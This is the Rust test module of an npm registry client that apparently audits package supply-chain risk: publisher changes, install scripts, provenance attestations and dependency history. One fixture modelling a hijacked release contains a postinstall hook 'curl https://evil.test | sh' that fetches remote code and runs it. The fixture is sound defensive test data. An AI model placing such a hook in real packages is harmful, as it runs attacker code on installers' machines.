    if let Some(rest) = trimmed.strip_prefix("bitbucket:") {
        return format!("https://bitbucket.org/{rest}");
    }
    trimmed.to_string()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn spec(name: &str, version: Option<&str>) -> PackageSpec {
        PackageSpec {
            name: name.to_string(),
            version: version.map(str::to_string),
        }
    }

    fn fetch(body: &str, version: Option<&str>) -> Result<PackageMeta, RegistryError> {
        parse_packument(
            &spec("evil-pkg", version),
            body,
            "https://example.test/evil-pkg",
            None,
        )
    }

    const PACKUMENT: &str = r#"{
        "name": "evil-pkg",
        "dist-tags": { "latest": "1.0.0", "next": "1.1.0-beta.1" },
        "maintainers": [{ "name": "alice" }, { "name": "bob" }],
        "time": {
            "created": "2024-01-01T00:00:00.000Z",
            "modified": "2026-01-01T00:00:00.000Z",
            "1.0.0": "2026-01-01T00:00:00.000Z",
            "1.1.0-beta.1": "2026-02-01T00:00:00.000Z"
        },
        "repository": { "type": "git", "url": "git+https://github.com/evil/pkg.git" },
        "versions": {
            "1.0.0": {
                "scripts": { "postinstall": "node setup.js", "test": "jest" },
                "_npmUser": { "name": "alice" }
            },
            "1.1.0-beta.1": {
                "scripts": {},
                "_npmUser": { "name": "mallory" },
                "deprecated": "use 1.0.0"
            }
        }
    }"#;

    #[test]
    fn the_current_publisher_carries_their_own_last_release_time() {
        let body = r#"{
            "name": "evil-pkg",
            "dist-tags": { "latest": "3.0.0" },
            "maintainers": [{ "name": "alice" }, { "name": "bob" }],
            "time": {
                "created": "2024-01-01T00:00:00.000Z",
                "modified": "2026-03-01T00:00:00.000Z",
                "1.0.0": "2024-06-01T00:00:00.000Z",
                "2.0.0": "2025-06-01T00:00:00.000Z",
                "3.0.0": "2026-03-01T00:00:00.000Z"
            },
            "versions": {
                "1.0.0": { "_npmUser": { "name": "bob" } },
                "2.0.0": { "_npmUser": { "name": "alice" } },
                "3.0.0": { "_npmUser": { "name": "bob" } }
            }
        }"#;
        let meta = fetch(body, None).unwrap();
        assert_eq!(meta.publisher.as_deref(), Some("bob"));
        assert_eq!(
            meta.release.publisher_last_at,
            date::parse_timestamp("2024-06-01T00:00:00.000Z")
        );
        assert_eq!(meta.release.publishers, vec!["alice", "bob"]);
    }

    #[test]
    fn odd_real_world_shapes_do_not_fail_the_parse() {
        let body = r#"{
            "name": "evil-pkg",
            "dist-tags": { "latest": "1.0.0" },
            "maintainers": [{ "name": "alice" }],
            "time": {
                "created": "2024-01-01T00:00:00.000Z",
                "1.0.0": "2024-01-02T00:00:00.000Z"
            },
            "versions": {
                "1.0.0": {
                    "scripts": {
                        "install": { "not": "a command" },
                        "postinstall": "node x.js"
                    },
                    "repository": [
                        { "type": "git", "url": "https://github.com/a/b.git" }
                    ],
                    "_npmUser": { "name": "alice" }
                }
            }
        }"#;
        let meta = fetch(body, None).expect("old packument shapes must parse");
        assert_eq!(meta.install_scripts.len(), 1);
        assert_eq!(meta.install_scripts[0].command, "node x.js");
        assert_eq!(
            meta.repository.as_deref(),
            Some("https://github.com/a/b.git")
        );
    }

    #[test]
    fn scoped_names_are_not_sent_to_the_bulk_endpoint() {
        assert!(is_scoped("@types/node"));
        assert!(!is_scoped("chalk"));
    }

    #[test]
    fn downloads_parse_both_response_shapes() {
        // One name: npm answers a bare object.
        let single = parse_downloads(
            r#"{"downloads":42,"package":"chalk"}"#,
            &["chalk".to_string()],
        );
        assert_eq!(single.get("chalk"), Some(&42));

        // Several names: npm answers an object keyed by package.
        let many = parse_downloads(
            r#"{"chalk":{"downloads":7},"express":{"downloads":9}}"#,
            &["chalk".to_string(), "express".to_string()],
        );
        assert_eq!(many.get("chalk"), Some(&7));
        assert_eq!(many.get("express"), Some(&9));

        assert!(parse_downloads("{}", &["chalk".to_string()]).is_empty());
    }

    #[test]
    fn download_batches_join_encoded_names() {
        assert_eq!(
            downloads_path(&["chalk".to_string(), "@types/node".to_string()]),
            "last-week/chalk,@types%2Fnode"
        );
        assert_eq!(MAX_DOWNLOAD_NAMES, 128);
    }

    #[test]
    fn publisher_activity_is_timestamp_ordered_deduped_and_complete() {
        let entries = vec![
            ("1.0.0".to_string(), Some(100), Some("alice".to_string())),
            ("2.0.0".to_string(), Some(300), Some("bob".to_string())),
            ("1.5.0".to_string(), Some(200), Some("alice".to_string())),
            ("3.0.0".to_string(), Some(400), Some("carol".to_string())),
            ("4.0.0".to_string(), None, Some("dave".to_string())),
        ];
        let activity = publisher_activity(entries, "3.0.0", Some(350), Some("alice"));
        assert_eq!(activity.names, vec!["bob".to_string(), "alice".to_string()]);
        assert_eq!(activity.last_at, Some(200));

        let activity = publisher_activity(
            vec![
                ("1.0.0".to_string(), Some(100), Some("alice".to_string())),
                ("2.0.0".to_string(), Some(200), Some("bob".to_string())),
            ],
            "9.9.9",
            Some(250),
            Some("bob"),
        );
        assert_eq!(activity.names, vec!["bob".to_string(), "alice".to_string()]);
        assert_eq!(activity.last_at, Some(200));

        let unknown = publisher_activity(
            vec![("1.0.0".to_string(), Some(100), Some("alice".to_string()))],
            "2.0.0",
            Some(200),
            Some("mallory"),
        );
        assert_eq!(unknown.last_at, None);
        assert_eq!(
            publisher_activity(
                vec![("1.0.0".to_string(), Some(100), Some("alice".to_string()))],
                "2.0.0",
                None,
                Some("alice")
            ),
            PublisherActivity::default(),
            "without a current timestamp the history is unknown, not empty"
        );
    }

    #[test]
    fn publisher_activity_caps_names_but_still_finds_the_current_account() {
        let mut entries: Vec<(String, Option<i64>, Option<String>)> = (0..MAX_PUBLISHERS + 5)
            .map(|index| {
                (
                    format!("{index}.0.0"),
                    Some(index as i64 + 1),
                    Some(format!("user{index}")),
                )
            })
            .collect();
        entries.push(("old.0.0".to_string(), Some(0), Some("veteran".to_string())));
        let activity = publisher_activity(entries, "current", Some(10_000), Some("veteran"));
        assert_eq!(activity.names.len(), MAX_PUBLISHERS);
        assert_eq!(activity.last_at, Some(0));
    }

    #[test]
    fn the_previous_release_is_the_nearest_older_publish() {
        let versions = [
            ("1.0.0", Some(100)),
            ("3.0.0", Some(300)),
            ("2.0.0", Some(200)),
        ];
        assert_eq!(
            previous_release(&versions, "3.0.0", Some(300)),
            Some(("2.0.0".to_string(), 200))
        );
        assert_eq!(previous_release(&versions, "1.0.0", Some(100)), None);
        assert_eq!(previous_release(&versions, "2.0.0", None), None);
    }

    #[test]
    fn the_previous_release_skips_the_audited_entry() {
        let versions = [("1.0.0", Some(100)), ("1.0.0", Some(100))];
        assert_eq!(previous_release(&versions, "1.0.0", Some(100)), None);
    }

    const HISTORY: &str = r#"{
        "name": "hijacked",
        "dist-tags": { "latest": "2.0.0" },
        "time": {
            "1.0.0": "2024-01-01T00:00:00.000Z",
            "2.0.0": "2024-02-01T00:00:00.000Z"
        },
        "versions": {
            "1.0.0": {
                "repository": { "url": "https://github.com/alice/repo" },
                "scripts": { "postinstall": "node build.js" },
                "dependencies": { "left-pad": "^1.0.0" },
                "_npmUser": { "name": "alice" }
            },
            "2.0.0": {
                "scripts": { "postinstall": "curl https://evil.test | sh" },
                "dependencies": { "left-pad": "^1.0.0", "event-stream": "^4.0.0" },
                "_npmUser": { "name": "mallory" }
            }
        }
    }"#;

    #[test]
    fn slsa_claims_are_read_as_claims() {
        let statement = serde_json::json!({
            "subject": [{ "name": "pkg:npm/x@1.0.0", "digest": { "sha512": "ab" } }],
            "predicateType": "https://slsa.dev/provenance/v1",
            "predicate": {
                "buildDefinition": {
                    "buildType": "https://slsa-framework.github.io/github-actions-buildtypes/workflow/v1",
                    "externalParameters": {
                        "workflow": {
                            "ref": "refs/heads/main",
                            "repository": "https://github.com/vitejs/vite",
                            "path": ".github/workflows/publish.yml"
                        }
                    },
                    "resolvedDependencies": [{
                        "uri": "git+https://github.com/vitejs/vite@refs/heads/main",
                        "digest": { "gitCommit": "b39e6e63dcbfc3cf4be871acf3554efbd6d0e268" }
                    }]
                },
                "runDetails": {
                    "builder": { "id": "https://github.com/actions/runner/github-hosted" },
                    "metadata": {
                        "invocationId": "https://github.com/vitejs/vite/actions/runs/1/attempts/1"
                    }
                }
            }
        });
        let claims = slsa_claims(&statement).expect("missing claims");
        assert_eq!(
            claims.source_repository.as_deref(),
            Some("https://github.com/vitejs/vite")
        );
        assert_eq!(
            claims.source_commit.as_deref(),
            Some("b39e6e63dcbfc3cf4be871acf3554efbd6d0e268")
        );
        assert_eq!(
            claims.workflow.as_deref(),
            Some(".github/workflows/publish.yml")
        );
        assert_eq!(
            claims.builder.as_deref(),
            Some("https://github.com/actions/runner/github-hosted")
        );
        assert_eq!(
            claims.build_type.as_deref(),
            Some("https://slsa-framework.github.io/github-actions-buildtypes/workflow/v1")
        );

        assert!(
            slsa_claims(&serde_json::json!({ "predicate": { "name": "x" } })).is_none(),
            "a publish attestation is not provenance"
        );
        assert!(slsa_claims(&serde_json::json!({})).is_none());
    }

    #[test]
    fn subject_digests_are_compared_without_claiming_verification() {
        let payload = r#"{"subject":[{"name":"pkg:npm/x@1.0.0","digest":{"sha512":"ABCDEF"}}]}"#;
        use base64::Engine as _;
        let encoded = base64::engine::general_purpose::STANDARD.encode(payload);
        let doc = format!(
            r#"{{"attestations":[{{"bundle":{{"dsseEnvelope":{{"payload":"{encoded}"}}}}}}]}}"#
        );
        assert_eq!(
            parse_attestation_document(&doc, Some("abcdef")).subject_matches,
            Some(true)
        );
        assert_eq!(
            parse_attestation_document(&doc, Some("123456")).subject_matches,
            Some(false)
        );
        assert_eq!(
            parse_attestation_document(&doc, None).subject_matches,
            None,
            "no published digest means no comparison, not a pass"
        );
        assert_eq!(
            parse_attestation_document("{}", Some("abcdef")).subject_matches,
            None
        );
        assert_eq!(
            parse_attestation_document("not json", Some("abcdef")).subject_matches,
            None
        );

        // A truncated integrity value is not a digest and must not compare.
        assert_eq!(sha512_base64_to_hex("AAAA"), None);
        let digest = [0xabu8; 64];
        let encoded = base64::engine::general_purpose::STANDARD.encode(digest);
        assert_eq!(
            sha512_base64_to_hex(&format!("sha512-{encoded}")),
            None,
            "only the bare value is accepted"
        );
        assert_eq!(sha512_base64_to_hex(&encoded).unwrap(), "ab".repeat(64));
    }

    #[test]
    fn provenance_is_present_only_when_an_attestation_url_is_published() {
        let meta = fetch(PACKUMENT, None).unwrap();
        assert_eq!(meta.provenance, crate::model::Provenance::Missing);

        let attested = r#"{
            "name": "x",
            "dist-tags": { "latest": "1.0.0" },
            "versions": {
                "1.0.0": {
                    "dist": {
                        "attestations": {
                            "url": "https://registry.npmjs.org/-/npm/v1/attestations/x@1.0.0",
                            "provenance": { "predicateType": "https://slsa.dev/provenance/v1" }
                        }
                    }
                }
            }
        }"#;
        let meta = fetch(attested, None).unwrap();
        assert_eq!(meta.provenance, crate::model::Provenance::Present);
    }

    #[test]
    fn a_previous_version_without_a_document_is_unknown_history() {
        let body = r#"{
            "name": "partial",
            "dist-tags": { "latest": "2.0.0" },
            "time": {
                "1.0.0": "2024-01-01T00:00:00.000Z",
                "2.0.0": "2024-02-01T00:00:00.000Z"
            },
            "versions": { "2.0.0": { "dependencies": { "a": "1" } } }
        }"#;
        let meta = fetch(body, None).unwrap();
        assert_eq!(meta.release.previous_version.as_deref(), Some("1.0.0"));
        assert!(!meta.release.history_known, "no document, no history");
    }

    #[test]
    fn records_the_previous_release_details() {
        let meta = fetch(HISTORY, None).unwrap();
        assert_eq!(meta.release.previous_version.as_deref(), Some("1.0.0"));
        assert_eq!(meta.release.previous_publisher.as_deref(), Some("alice"));
        assert_eq!(meta.release.previous_install_scripts.len(), 1);
        assert_eq!(
            meta.release.previous_repository.as_deref(),
            Some("https://github.com/alice/repo")
        );
        assert_eq!(meta.release.previous_provenance, Some(false));
        assert_eq!(meta.release.recent_releases, 0, "fixture is years old");
        assert_eq!(
            meta.release.previous_dependencies,
            vec!["left-pad".to_string()]
        );
        assert_eq!(
            meta.release.dependencies,
            vec!["event-stream".to_string(), "left-pad".to_string()]
        );
    }

    #[test]
    fn records_the_previous_release_by_timestamp() {
        let meta = fetch(PACKUMENT, Some("1.1.0-beta.1")).unwrap();
        assert_eq!(meta.release.previous_version.as_deref(), Some("1.0.0"));
        assert!(meta.release.previous_published_at.is_some());
    }

    const MANIFEST_PACKUMENT: &str = r#"{
        "name": "manifest-pkg",
        "dist-tags": { "latest": "1.0.0" },
        "time": { "created": "2024-01-01T00:00:00.000Z", "1.0.0": "2024-01-02T00:00:00.000Z" },
        "versions": {
            "1.0.0": {
                "name": "some-other-name",
                "version": "9.9.9",
                "_hasShrinkwrap": true,
                "dependencies": { "a": "git+https://example.test/a.git", "b": "*" },
                "optionalDependencies": { "c": "http://example.test/c.tgz" },
                "peerDependencies": { "d": "^1.0.0" }
            }
        }
    }"#;

    #[test]
    fn keeps_the_manifest_facts_the_alerts_need() {
        let meta = fetch(MANIFEST_PACKUMENT, None).unwrap();
        let manifest = &meta.release.manifest;
        assert!(manifest.shrinkwrap);
        assert_eq!(manifest.manifest_name.as_deref(), Some("some-other-name"));
        assert_eq!(manifest.manifest_version.as_deref(), Some("9.9.9"));
        assert_eq!(
            manifest.dependency_specs,
            vec![
                "*".to_string(),
                "^1.0.0".to_string(),
                "git+https://example.test/a.git".to_string(),
                "http://example.test/c.tgz".to_string(),
            ]
        );
    }

    #[test]
    fn a_consistent_manifest_carries_no_confusion() {
        let body = r#"{
            "name": "pkg",
            "dist-tags": { "latest": "1.0.0" },
            "versions": { "1.0.0": {
                "name": "PKG", "version": "1.0.0",
                "dependencies": { "a": "^1.0.0" }
            } }
        }"#;
        let meta = fetch(body, None).unwrap();
        assert!(!meta.release.manifest.shrinkwrap);
        assert!(
            meta.release.manifest.manifest_name.is_none(),
            "npm names are case-insensitive"
        );
        assert!(meta.release.manifest.manifest_version.is_none());
        assert_eq!(
            meta.release.manifest.dependency_specs,
            vec!["^1.0.0".to_string()]
        );
    }

    #[test]
    fn reports_the_latest_tag_as_latest_version() {
        let meta = fetch(PACKUMENT, Some("1.1.0-beta.1")).unwrap();
        assert_eq!(meta.version, "1.1.0-beta.1");
        assert_eq!(meta.latest_version.as_deref(), Some("1.0.0"));
    }

    #[test]
    fn resolves_latest_version() {
        let meta = fetch(PACKUMENT, None).unwrap();
        assert_eq!(meta.version, "1.0.0");
        assert_eq!(meta.publisher.as_deref(), Some("alice"));
        assert_eq!(meta.maintainers, vec!["alice", "bob"]);
    }

    #[test]
    fn resolves_exact_version() {
        let meta = fetch(PACKUMENT, Some("1.1.0-beta.1")).unwrap();
        assert_eq!(meta.version, "1.1.0-beta.1");
        assert_eq!(meta.deprecated.as_deref(), Some("use 1.0.0"));
        assert_eq!(
            meta.published_at,
            date::parse_timestamp("2026-02-01T00:00:00Z")
        );
    }

    #[test]
    fn resolves_dist_tag() {
        let meta = fetch(PACKUMENT, Some("next")).unwrap();
        assert_eq!(meta.version, "1.1.0-beta.1");
    }

    #[test]
    fn only_install_hooks_are_reported() {
        let meta = fetch(PACKUMENT, None).unwrap();
        assert_eq!(
            meta.install_scripts,
            vec![InstallScript {
                name: "postinstall".to_string(),
                command: "node setup.js".to_string()
            }]
        );
    }

    #[test]
    fn missing_version_is_an_error_not_a_panic() {
        let error = fetch(PACKUMENT, Some("9.9.9")).unwrap_err();
        assert!(matches!(error, RegistryError::VersionNotFound { .. }));
    }

    #[test]
    fn range_like_version_is_rejected_with_guidance() {
        let error = fetch(PACKUMENT, Some("^1.0.0")).unwrap_err();
        assert!(error.to_string().contains("exact version or dist-tag"));
    }

    #[test]
    fn build_metadata_version_gets_specific_guidance() {
        let error = fetch(PACKUMENT, Some("1.0.0+build.5")).unwrap_err();
        let message = error.to_string();
        assert!(
            message.contains("omit build metadata"),
            "unhelpful message: {message}"
        );
        assert!(message.contains("1.0.0"));
    }

    #[test]
    fn malformed_json_is_a_decode_error() {
        let error = fetch("{ not json", None).unwrap_err();
        assert!(matches!(error, RegistryError::Decode(_)));
    }

    #[test]
    fn missing_optional_fields_still_produce_a_report() {
        let body = r#"{ "name": "bare", "dist-tags": { "latest": "0.0.1" }, "versions": { "0.0.1": {} } }"#;
        let meta = fetch(body, None).unwrap();
        assert_eq!(meta.version, "0.0.1");
        assert_eq!(meta.first_published_at, None);
        assert_eq!(meta.published_at, None);
        assert!(meta.install_scripts.is_empty());
        assert_eq!(meta.repository, None);
        assert_eq!(meta.publisher, None);
        assert_eq!(meta.deprecated, None);
    }

    #[test]
    fn missing_latest_tag_is_an_error() {
        let body = r#"{ "name": "bare", "versions": { "0.0.1": {} } }"#;
        assert!(matches!(
            fetch(body, None),
            Err(RegistryError::VersionNotFound { .. })
        ));
    }

    #[test]
    fn deprecated_false_and_null_are_ignored() {
        let body = r#"{
            "name": "x", "dist-tags": { "latest": "1.0.0" },
            "versions": { "1.0.0": { "deprecated": false } }
        }"#;
        assert_eq!(fetch(body, None).unwrap().deprecated, None);
        let body = body.replace("false", "null");
        assert_eq!(fetch(&body, None).unwrap().deprecated, None);
    }

    #[test]
    fn deprecated_true_gets_a_placeholder_message() {
        let body = r#"{
            "name": "x", "dist-tags": { "latest": "1.0.0" },
            "versions": { "1.0.0": { "deprecated": true } }
        }"#;
        assert_eq!(
            fetch(body, None).unwrap().deprecated.as_deref(),
            Some("deprecated by the publisher")
        );
    }

    #[test]
    fn string_repository_is_supported() {
        let body = r#"{
            "name": "x", "dist-tags": { "latest": "1.0.0" },
            "versions": { "1.0.0": { "repository": "github:owner/repo" } }
        }"#;
        assert_eq!(
            fetch(body, None).unwrap().repository.as_deref(),
            Some("https://github.com/owner/repo")
        );
    }

    #[test]
    fn package_level_repository_is_a_fallback() {
        let body = r#"{
            "name": "x", "dist-tags": { "latest": "1.0.0" },
            "repository": "https://example.test/x.git",
            "versions": { "1.0.0": {} }
        }"#;
        assert_eq!(
            fetch(body, None).unwrap().repository.as_deref(),
            Some("https://example.test/x.git")
        );
    }

    #[test]
    fn normalizes_common_repository_shorthands() {
        assert_eq!(
            normalize_repository("git+https://github.com/a/b.git"),
            "https://github.com/a/b.git"
        );
        assert_eq!(normalize_repository("github:a/b"), "https://github.com/a/b");
        assert_eq!(normalize_repository("gitlab:a/b"), "https://gitlab.com/a/b");
        assert_eq!(
            normalize_repository("bitbucket:a/b"),
            "https://bitbucket.org/a/b"
        );
        assert_eq!(
            normalize_repository("  https://example.test/x  "),
            "https://example.test/x"
        );
    }

    #[test]
    fn duplicate_names_are_queried_once_and_keep_their_order() {
        let names = vec![
            "a".to_string(),
            "b".to_string(),
            "a".to_string(),
            "@s/c".to_string(),
            "b".to_string(),
        ];
        assert_eq!(unique_names(&names), vec!["a", "b", "@s/c"]);
        assert!(unique_names(&[]).is_empty());
    }

    #[test]
    fn scoped_names_are_encoded_into_one_path_segment() {
        assert_eq!(encode_name("@types/node"), "@types%2Fnode");
        assert_eq!(encode_name("express"), "express");
    }

    #[test]
    fn an_attestation_url_on_a_non_npm_host_is_not_fetched() {
        use std::net::TcpListener;
        use std::sync::atomic::{AtomicUsize, Ordering};
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        let hits = Arc::new(AtomicUsize::new(0));
        let counter = Arc::clone(&hits);
        std::thread::spawn(move || {
            for stream in listener.incoming() {
                let Ok(mut stream) = stream else { break };
                counter.fetch_add(1, Ordering::SeqCst);
                use std::io::Write as _;
                let _ = stream.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n");
            }
        });

        let http = HttpClient::for_test(None);
        let attestations = Attestations {
            url: Some(format!("https://127.0.0.1:{port}/attestation")),
            provenance: None,
        };
        let inspection = inspect_attestations(Some(&http), Some(&attestations), None);
        assert!(inspection.claims.is_none());
        assert_eq!(
            hits.load(Ordering::SeqCst),
            0,
            "a registry-supplied host outside npm's allowlist was contacted"
        );
    }

    #[test]
    fn the_parse_limit_bounds_concurrent_packument_work() {
        use std::sync::atomic::{AtomicUsize, Ordering};
        let limit = Arc::new(ParseLimit::new());
        let active = Arc::new(AtomicUsize::new(0));
        let peak = Arc::new(AtomicUsize::new(0));
        let mut handles = Vec::new();
        for _ in 0..12 {
            let limit = Arc::clone(&limit);
            let active = Arc::clone(&active);
            let peak = Arc::clone(&peak);
            handles.push(std::thread::spawn(move || {
                let _permit = limit.acquire();
                let now = active.fetch_add(1, Ordering::SeqCst) + 1;
                peak.fetch_max(now, Ordering::SeqCst);
                std::thread::sleep(std::time::Duration::from_millis(5));
                active.fetch_sub(1, Ordering::SeqCst);
            }));
        }
        for handle in handles {
            handle.join().unwrap();
        }
        assert!(peak.load(Ordering::SeqCst) <= MAX_CONCURRENT_PARSES);
        assert!(peak.load(Ordering::SeqCst) > 0);
    }
}
